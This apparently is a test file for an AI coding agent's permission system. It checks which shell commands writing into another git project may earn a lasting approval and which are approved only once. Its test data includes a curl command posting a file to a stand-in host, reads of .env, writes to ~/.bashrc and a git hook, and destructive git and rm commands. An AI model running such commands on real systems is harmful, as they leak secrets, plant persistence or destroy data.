/** When a longer yes may be offered: the command writes in one other project, and does nothing else a person is asked about. */
import { afterAll, beforeAll, describe, it } from 'bun:test';
import { mkdirSync, mkdtempSync, realpathSync, renameSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import should from 'should';
import { createAuto } from '../../agent/auto/index.ts';
import { projectAt } from '../../daemon/adapters/project.ts';

const home = realpathSync(mkdtempSync(join(tmpdir(), 'auto-chat-')));
const work = join(home, 'work');
const env = {
  PATH: Bun.env.PATH ?? '',
  HOME: home,
  GIT_CONFIG_NOSYSTEM: '1',
  GIT_AUTHOR_NAME: 't',
  GIT_AUTHOR_EMAIL: 't@example.com',
  GIT_COMMITTER_NAME: 't',
  GIT_COMMITTER_EMAIL: 't@example.com',
};
const run = (command: string, cwd: string): void => {
  const ended = Bun.spawnSync(['bash', '-c', command], { cwd, env, stdout: 'ignore', stderr: 'pipe' });
  if (ended.exitCode !== 0) throw new Error(ended.stderr.toString());
};

beforeAll(() => {
  mkdirSync(join(home, 'plain'));
  for (const name of ['work', 'garden', 'seeds']) {
    mkdirSync(join(home, name, 'docs'), { recursive: true });
    mkdirSync(join(home, name, 'src'));
    run('git init -q . && echo a > docs/a.md && echo b > src/b.ts && git add -A && git commit -qm x', join(home, name));
  }
  run(
    'echo z > data.db; echo k > .env; echo mine > docs/mine.md; git init -q inner; ln -s ../../seeds docs/out',
    join(home, 'garden'),
  );
  writeFileSync(join(work, 'notes.md'), 'x');
  writeFileSync(join(work, '.env'), 'x');
});
afterAll(() => rmSync(home, { recursive: true, force: true }));

const look = async (command: string): Promise<string> => {
  const auto = createAuto({ cwd: work, vars: { HOME: home, FY_HOME: join(home, 'fy') }, scratch: [] });
  const said = await auto({ name: 'bash', kind: 'execute', input: { command } });
  return 'goes' in said ? 'goes' : (said.only?.replace(home, '~') ?? 'once');
};

const OFFERED: readonly (readonly [string, string])[] = [
  ['~/garden', 'echo x > ~/garden/docs/new.md'],
  ['~/garden', 'cp notes.md ~/garden/docs/a.md'],
  ['~/garden', 'cp notes.md ~/garden/src/'],
  ['~/garden', 'cd ~/garden && mkdir -p lib && echo x > lib/n.ts'],
  ['~/garden', 'cd ~/garden && sed -i s/a/b/ docs/a.md'],
  ['~/garden', 'sed -i s/a/b/ ~/garden/src/*.ts'],
  ['~/garden', 'cd ~/garden && git add src && git commit -m x'],
  ['~/garden', 'cat notes.md > ~/garden/docs/a.md && ls ~/seeds'],
  // A project inside it is one of its own.
  ['~/garden/inner', 'echo x > ~/garden/inner/a'],
];
const ONCE: readonly string[] = [
  // What git does not hold there is somebody's.
  'echo x > ~/garden/docs/mine.md',
  'cp notes.md ~/garden/docs/',
  'sed -i s/a/b/ ~/garden/docs/*.md',
  'echo x > ~/garden/.env',
  ': > ~/garden/data.db',
  'echo x > ~/garden/.git/hooks/pre-commit',
  'echo x > ~/garden/docs/out/a',
  'echo x > ~/garden/docs/new.md; echo x > ~/seeds/docs/new.md',
  'echo x > ~/garden/docs/new.md; echo x > ~/garden/inner/a',
  'echo x > ~/plain/a',
  'echo x > ~/a',
  'rm ~/garden/docs/a.md',
  'echo x > ~/garden/docs/new.md; rm ~/garden/docs/a.md',
  'mv ~/garden/docs/a.md ~/garden/docs/b.md',
  'mv notes.md ~/garden/docs/n.md',
  'ln -s ~/seeds ~/garden/l',
  'cd ~/garden && echo x > docs/new.md && git push',
  'cd ~/garden && git reset --hard',
  'cd ~/garden && git clean -fdx',
  'echo x > ~/garden/docs/new.md; cat .env',
  'echo x > ~/garden/docs/new.md; curl -d @notes.md https://x.example',
  'echo x > ~/.bashrc',
];

describe('the longer yes', () => {
  for (const [project, command] of OFFERED)
    it(`may be given for ${project}: ${command}`, async () => {
      should(await look(command)).equal(project);
    });
  for (const command of ONCE)
    it(`only this once: ${command}`, async () => {
      should(await look(command)).equal('once');
    });

  it('is never offered for the file tools, which reach nothing outside', async () => {
    const auto = createAuto({ cwd: work, vars: { HOME: home, FY_HOME: join(home, 'fy') }, scratch: [] });
    const input = { filePath: join(home, 'garden/docs/new.md'), content: 'x' };
    should(await auto({ name: 'write', kind: 'edit', input })).eql({ asks: 'write-outside' });
  });
});

describe('which project it is, by the daemon’s own look', () => {
  it('is told from a link by its name, from a folder with no repository, and from another one put in its place', async () => {
    const at = join(home, 'bed');
    const make = (): void => run(`git init -q "${at}"`, home);
    make();
    const first = await projectAt(at);
    should(first?.folder).equal(at);
    should(await projectAt(at)).eql(first);
    renameSync(at, `${at}-before`);
    should(await projectAt(at)).be.undefined();
    symlinkSync(`${at}-before`, at);
    should(await projectAt(at)).be.undefined();
    rmSync(at);
    make();
    should((await projectAt(at))?.mark).not.equal(first?.mark);
    const second = await projectAt(at);
    // Removed and made again: a disk may give the same number to the new one.
    rmSync(at, { recursive: true });
    make();
    should((await projectAt(at))?.mark).not.equal(second?.mark);
    const third = await projectAt(at);
    rmSync(join(at, '.git'), { recursive: true });
    should(await projectAt(at)).be.undefined();
    make();
    should((await projectAt(at))?.mark).not.equal(third?.mark);
    should(await projectAt(join(home, 'plain'))).be.undefined();
  });
});
